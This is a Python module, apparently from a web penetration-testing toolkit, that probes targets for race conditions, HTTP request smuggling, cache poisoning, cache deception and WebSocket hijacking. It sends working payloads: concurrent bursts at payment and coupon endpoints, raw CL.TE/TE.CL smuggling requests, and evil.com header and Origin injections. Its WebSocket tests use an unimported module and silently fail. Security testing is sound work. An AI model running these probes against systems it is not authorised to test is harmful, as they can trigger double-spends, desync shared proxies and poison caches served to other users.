#!/usr/bin/env python3
"""
race_smuggling.py - Race Conditions, HTTP Request Smuggling & Cache Poisoning

Covers:
- Race conditions (TOCTOU): double-spend, concurrent registration, coupon abuse
- HTTP Request Smuggling: CL.TE, TE.CL, TE.TE variants
- Web Cache Poisoning via unkeyed headers
- Cache Deception attacks
- Request Tunneling (HTTP/2 → HTTP/1 downgrade)
"""

import requests
import socket
import sys
import time
import re
import json
import threading
from urllib.parse import urljoin, urlparse
from typing import List, Dict, Optional
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []

def finding(severity, title, url, detail, evidence=""):
    f = {"module": "race_smuggling", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# Race Conditions
# ─────────────────────────────────────────────────────────

def race_condition_burst(url: str, session: requests.Session,
                          method: str = "POST",
                          body: dict = None,
                          num_requests: int = 25,
                          label: str = "race") -> List[requests.Response]:
    """Send N identical requests simultaneously via threading."""
    responses = []
    lock = threading.Lock()

    def send():
        try:
            if method.upper() == "POST":
                r = requests.post(url, json=body or {},
                                  headers=dict(session.headers),
                                  verify=False, timeout=15)
            elif method.upper() == "GET":
                r = requests.get(url, headers=dict(session.headers),
                                 verify=False, timeout=15)
            else:
                r = requests.request(method, url, json=body or {},
                                     headers=dict(session.headers),
                                     verify=False, timeout=15)
            with lock:
                responses.append(r)
        except Exception:
            pass

    threads = [threading.Thread(target=send) for _ in range(num_requests)]
    # Start all threads as simultaneously as possible
    barrier = threading.Barrier(num_requests)

    def send_synced():
        barrier.wait()
        send()

    threads = [threading.Thread(target=send_synced) for _ in range(num_requests)]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=20)

    return responses


def _is_html(response):
    ctype = (response.headers.get("Content-Type") or "").lower()
    return "html" in ctype


def analyze_race_responses(responses: List[requests.Response], url: str,
                            label: str, expected_success_count: int = 1,
                            success_filter=None):
    """Analyze race responses for TOCTOU vulnerabilities.

    HTML catch-all pages are excluded: an SPA returning 200 for every path is
    not proof that the raced operation succeeded.
    """
    if not responses:
        return

    status_counts = {}
    for r in responses:
        status_counts[r.status_code] = status_counts.get(r.status_code, 0) + 1

    def succeeded(r):
        if r.status_code not in (200, 201) or _is_html(r):
            return False
        return success_filter(r) if success_filter is not None else True

    success_count = sum(1 for r in responses if succeeded(r))

    if success_count > expected_success_count:
        finding("HIGH", f"Race condition ({label}): {success_count} concurrent successes",
                url,
                f"Expected ≤{expected_success_count} success, got {success_count}",
                f"Status distribution: {status_counts}")
    else:
        print(f"   Race [{label}]: {status_counts} — no anomaly detected")


def test_double_spend(base_url: str, session: requests.Session):
    """Test withdrawal/transfer endpoints for double-spend via race."""
    endpoints = [
        ("/api/withdraw", {"amount": 1, "to": "0x0000"}),
        ("/api/transfer", {"amount": 1, "recipient": "other_user"}),
        ("/api/redeem", {"code": "DISCOUNT10"}),
        ("/api/coupon/apply", {"code": "SAVE50"}),
        ("/api/gift-card/redeem", {"code": "GC123456"}),
        ("/api/vote", {"candidate_id": 1}),
        ("/api/like", {"post_id": 1}),
    ]
    print(f"\033[1;35m[*] Race condition (double spend): {base_url}\033[0m")
    for path, body in endpoints:
        url = urljoin(base_url, path)
        try:
            # Quick check: does endpoint exist?
            probe = session.post(url, json=body, verify=False, timeout=5)
            if probe.status_code in [404, 405, 410]:
                continue
        except Exception:
            continue

        responses = race_condition_burst(url, session, "POST", body, num_requests=20)
        analyze_race_responses(responses, url, f"double-spend:{path}", expected_success_count=1)


def _registration_success(response):
    """A registration succeeded only if the body looks like a created user."""
    ctype = (response.headers.get("Content-Type") or "").lower()
    if "json" not in ctype:
        return False
    text = (response.text or "").lower()
    return any(token in text for token in
               ('"token"', '"authentication"', '"created"', '"success"',
                '"user"', '"id"'))


def test_concurrent_registration(base_url: str, session: requests.Session):
    """Test account creation for duplicate registration via race."""
    reg_paths = [
        "/api/register", "/api/signup", "/api/users/create",
        "/api/auth/register", "/register",
    ]
    test_email = f"racetest+{int(time.time())}@example.com"
    body = {"email": test_email, "username": "racetest",
            "password": "RaceTest123!"}

    print(f"\033[1;35m[*] Race condition (registration): {base_url}\033[0m")
    for path in reg_paths:
        url = urljoin(base_url, path)
        try:
            probe = session.post(url, json=body, verify=False, timeout=5)
            if probe.status_code in [404, 405] or _is_html(probe):
                continue
        except Exception:
            continue

        # Create new unique email for each test
        test_body = {**body, "email": f"racetest+{int(time.time()*1000)}@example.com"}
        responses = race_condition_burst(url, session, "POST", test_body, num_requests=15)
        analyze_race_responses(responses, url, "concurrent-registration",
                               expected_success_count=1,
                               success_filter=_registration_success)


def test_toctou_file_operations(base_url: str, session: requests.Session):
    """Test file operation endpoints for TOCTOU."""
    file_endpoints = [
        ("/api/files/delete", {"file_id": 1}),
        ("/api/upload/complete", {"upload_id": "test"}),
        ("/api/checkout", {"cart_id": "test"}),
        ("/api/order/place", {"order_id": "test"}),
    ]
    for path, body in file_endpoints:
        url = urljoin(base_url, path)
        try:
            probe = session.post(url, json=body, verify=False, timeout=5)
            if probe.status_code in [404, 405]:
                continue
            responses = race_condition_burst(url, session, "POST", body, num_requests=10)
            analyze_race_responses(responses, url, f"toctou:{path}")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# HTTP Request Smuggling
# ─────────────────────────────────────────────────────────

def raw_http_request(host: str, port: int, payload: bytes, ssl_enabled: bool = False,
                     timeout: int = 10) -> Optional[bytes]:
    """Send a raw HTTP request over a socket."""
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
        if ssl_enabled:
            import ssl as ssl_mod
            ctx = ssl_mod.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl_mod.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.sendall(payload)
        response = b""
        sock.settimeout(timeout)
        while True:
            try:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                response += chunk
            except socket.timeout:
                break
        sock.close()
        return response
    except Exception:
        return None


def test_cl_te_smuggling(host: str, port: int, path: str = "/",
                          ssl_enabled: bool = True):
    """
    CL.TE Request Smuggling:
    Front-end uses Content-Length, back-end uses Transfer-Encoding.
    Smuggle a prefix 'G' to cause the next request to get 'GPOST'.
    """
    payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n"
        f"\r\n"
        f"G"
    ).encode()

    url = f"{'https' if ssl_enabled else 'http'}://{host}:{port}{path}"
    r1 = raw_http_request(host, port, payload, ssl_enabled)
    if not r1:
        return

    # Send a normal request to see if it gets the smuggled prefix
    normal = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    r2 = raw_http_request(host, port, normal, ssl_enabled)

    if r2 and b"GPOST" in r2:
        finding("CRITICAL", "HTTP Request Smuggling CL.TE confirmed",
                url, "GPOST method in second request confirms smuggling",
                r2[:300].decode(errors="replace"))
    elif r2 and b"400" not in r2 and b"501" not in r2:
        # Ambiguous — flag for manual review
        status_line = r2.split(b"\r\n")[0].decode(errors="replace")
        if "unrecognized" in r2.decode(errors="replace").lower() or \
           "invalid method" in r2.decode(errors="replace").lower():
            finding("HIGH", "Potential HTTP Request Smuggling CL.TE (manual confirm needed)",
                    url, "Second request received unexpected response",
                    status_line)


def test_te_cl_smuggling(host: str, port: int, path: str = "/",
                          ssl_enabled: bool = True):
    """
    TE.CL Request Smuggling:
    Front-end uses Transfer-Encoding, back-end uses Content-Length.
    """
    smuggled_body = "0\r\n\r\nX"
    chunk_size = hex(len(smuggled_body)).lstrip("0x").upper()

    payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{chunk_size}\r\n"
        f"{smuggled_body}\r\n"
        f"0\r\n"
        f"\r\n"
    ).encode()

    url = f"{'https' if ssl_enabled else 'http'}://{host}:{port}{path}"
    r1 = raw_http_request(host, port, payload, ssl_enabled)

    # Time-based detection: if second request is delayed, smuggling may work
    t_start = time.time()
    normal = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    r2 = raw_http_request(host, port, normal, ssl_enabled, timeout=15)
    elapsed = time.time() - t_start

    if r2 and b"X" in r2[:20]:
        finding("CRITICAL", "HTTP Request Smuggling TE.CL confirmed",
                url, "Smuggled 'X' prefix visible in next response",
                r2[:200].decode(errors="replace"))


def detect_te_header_obfuscation(host: str, port: int, path: str = "/",
                                  ssl_enabled: bool = True):
    """
    TE.TE obfuscation: use a mangled Transfer-Encoding header.
    If one of front/backend ignores it, smuggling is possible.
    """
    te_variants = [
        "Transfer-Encoding: xchunked",
        "Transfer-Encoding : chunked",
        "Transfer-Encoding: chunked, identity",
        "Transfer-Encoding:\tchunked",
        "Transfer-Encoding: x",
        'Transfer-Encoding: "chunked"',
        "X-Transfer-Encoding: chunked",
    ]

    url = f"{'https' if ssl_enabled else 'http'}://{host}:{port}{path}"
    for te_header in te_variants[:4]:
        payload = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 4\r\n"
            f"{te_header}\r\n"
            f"\r\n"
            f"5c\r\n"
            f"0\r\n"
            f"\r\n"
        ).encode()

        r = raw_http_request(host, port, payload, ssl_enabled)
        if r and b"400" not in r[:20] and b"501" not in r[:20]:
            status = r.split(b"\r\n")[0].decode(errors="replace")
            if "200" in status or "302" in status:
                finding("MEDIUM", f"TE.TE obfuscation accepted: {te_header.split(':')[1].strip()}",
                        url,
                        "Mangled TE header accepted — potential for TE.TE smuggling",
                        status)


def test_smuggling(base_url: str):
    """Run all smuggling probes on a target."""
    parsed = urlparse(base_url)
    host = parsed.netloc or parsed.hostname
    ssl_enabled = parsed.scheme == "https"
    port = parsed.port or (443 if ssl_enabled else 80)
    path = parsed.path or "/"

    # Strip port from host if present
    if ":" in host:
        host = host.split(":")[0]

    print(f"\033[1;35m[*] HTTP Request Smuggling → {host}:{port}\033[0m")
    test_cl_te_smuggling(host, port, path, ssl_enabled)
    test_te_cl_smuggling(host, port, path, ssl_enabled)
    detect_te_header_obfuscation(host, port, path, ssl_enabled)


# ─────────────────────────────────────────────────────────
# Web Cache Poisoning
# ─────────────────────────────────────────────────────────

CACHE_POISON_HEADERS = [
    # (header, payload_value, label)
    ("X-Forwarded-Host",   "evil.com", "xfh"),
    ("X-Host",             "evil.com", "xhost"),
    ("X-Forwarded-Server", "evil.com", "xfs"),
    ("X-Forwarded-Scheme", "https", "xscheme"),
    ("X-Original-URL",     "/admin", "xorigurl"),
    ("X-Rewrite-URL",      "/admin", "xrewrite"),
    ("X-Original-Host",    "evil.com", "xorighost"),
]

def test_cache_poisoning(base_url: str, session: requests.Session):
    """Test for web cache poisoning via unkeyed headers."""
    print(f"\033[1;35m[*] Cache poisoning probe: {base_url}\033[0m")
    # Get baseline response
    try:
        baseline = session.get(base_url, verify=False, timeout=10)
        baseline_body = baseline.text
    except Exception:
        return

    for header, value, label in CACHE_POISON_HEADERS:
        try:
            # Add cache-buster to avoid actual poisoning during tests
            cache_buster = f"?cb={label}{int(time.time())}"
            test_url = base_url + cache_buster
            r = session.get(test_url, headers={header: value},
                            verify=False, timeout=10)

            # Check if injected value reflected in response (script src, redirect, etc.)
            if value in r.text and value not in baseline_body:
                # Is it in a dangerous context?
                dangerous_contexts = [
                    f"src=\"{value}", f"src='{value}",
                    f"href=\"{value}", f"href='{value}",
                    f"action=\"{value}", f"Location: {value}",
                    f"url({value}", f"@import {value}",
                ]
                for ctx in dangerous_contexts:
                    if ctx.lower() in r.text.lower():
                        finding("HIGH", f"Cache poisoning via {header}",
                                test_url, f"{header}: {value}",
                                f"Value reflected in dangerous context: {ctx}")
                        break
                else:
                    finding("MEDIUM", f"Unkeyed header reflected ({header})",
                            test_url, f"{header}: {value}",
                            f"Value appears in response but not in dangerous context")

        except Exception:
            pass


def test_cache_deception(base_url: str, session: requests.Session):
    """Test for Web Cache Deception attack."""
    print(f"\033[1;35m[*] Cache deception probe: {base_url}\033[0m")
    # Try to access authenticated endpoints with static-looking suffixes
    authenticated_paths = [
        "/api/user/profile", "/api/account", "/api/me",
        "/dashboard", "/account/settings",
    ]
    static_suffixes = [".css", ".js", ".png", ".jpg", "/static.css", "/image.png"]

    for path in authenticated_paths:
        for suffix in static_suffixes[:3]:
            url = urljoin(base_url, path + suffix)
            try:
                # First request: authenticated
                r1 = session.get(url, verify=False, timeout=8)
                if r1.status_code != 200:
                    continue

                # Second request: unauthenticated
                unauth_session = requests.Session()
                unauth_session.headers.update(session.headers)
                unauth_session.headers.pop("Authorization", None)
                r2 = unauth_session.get(url, verify=False, timeout=8)

                # If unauthenticated gets the same body, cache deception may work
                if r2.status_code == 200 and r2.text == r1.text and len(r1.text) > 50:
                    # Check for sensitive content
                    if any(f in r1.text.lower() for f in [
                        "email", "username", "token", "balance", "wallet"
                    ]):
                        finding("HIGH", f"Web Cache Deception: {path}{suffix}",
                                url,
                                "Authenticated page served to unauthenticated user via cache",
                                r1.text[:300])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# WebSocket Security Tests
# ─────────────────────────────────────────────────────────

def test_websocket_security(base_url: str, session: requests.Session):
    """Test WebSocket endpoints for CSWSH, missing auth, and injection."""
    try:
        import websocket as ws_lib
    except ImportError:
        print("   [!] websocket-client not installed — skipping WS tests (pip install websocket-client)")
        return

    # Find WS endpoints
    try:
        r = session.get(base_url, verify=False, timeout=10)
        ws_urls = re.findall(r'wss?://[^\s"\']+', r.text)
    except Exception:
        return

    parsed = urlparse(base_url)
    host = parsed.netloc

    for ws_url in ws_urls[:5]:
        print(f"   \033[1;35m[*] WebSocket test: {ws_url}\033[0m")

        # Test 1: Connect without Origin header
        try:
            conn = ws_lib.create_connection(ws_url, timeout=5,
                                             sslopt={"cert_reqs": ssl.CERT_NONE})
            # If we connected without auth, that may be a finding
            conn.close()
            finding("MEDIUM", "WebSocket accessible without auth/origin check",
                    ws_url, "Connected without Authorization or Origin", "")
        except Exception:
            pass

        # Test 2: Connect with attacker Origin (CSWSH)
        try:
            conn = ws_lib.create_connection(
                ws_url, timeout=5,
                header={"Origin": "https://evil.com"},
                sslopt={"cert_reqs": ssl.CERT_NONE}
            )
            conn.close()
            finding("HIGH", "WebSocket accepts arbitrary Origin (CSWSH risk)",
                    ws_url, "Origin: https://evil.com accepted",
                    "Cross-site WebSocket hijacking may be possible")
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] Race/Smuggling/Cache → {target}\033[0m")

        # Race conditions
        test_double_spend(target, session)
        test_concurrent_registration(target, session)
        test_toctou_file_operations(target, session)

        # Request smuggling
        test_smuggling(target)

        # Cache attacks
        test_cache_poisoning(target, session)
        test_cache_deception(target, session)

        # WebSocket
        test_websocket_security(target, session)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
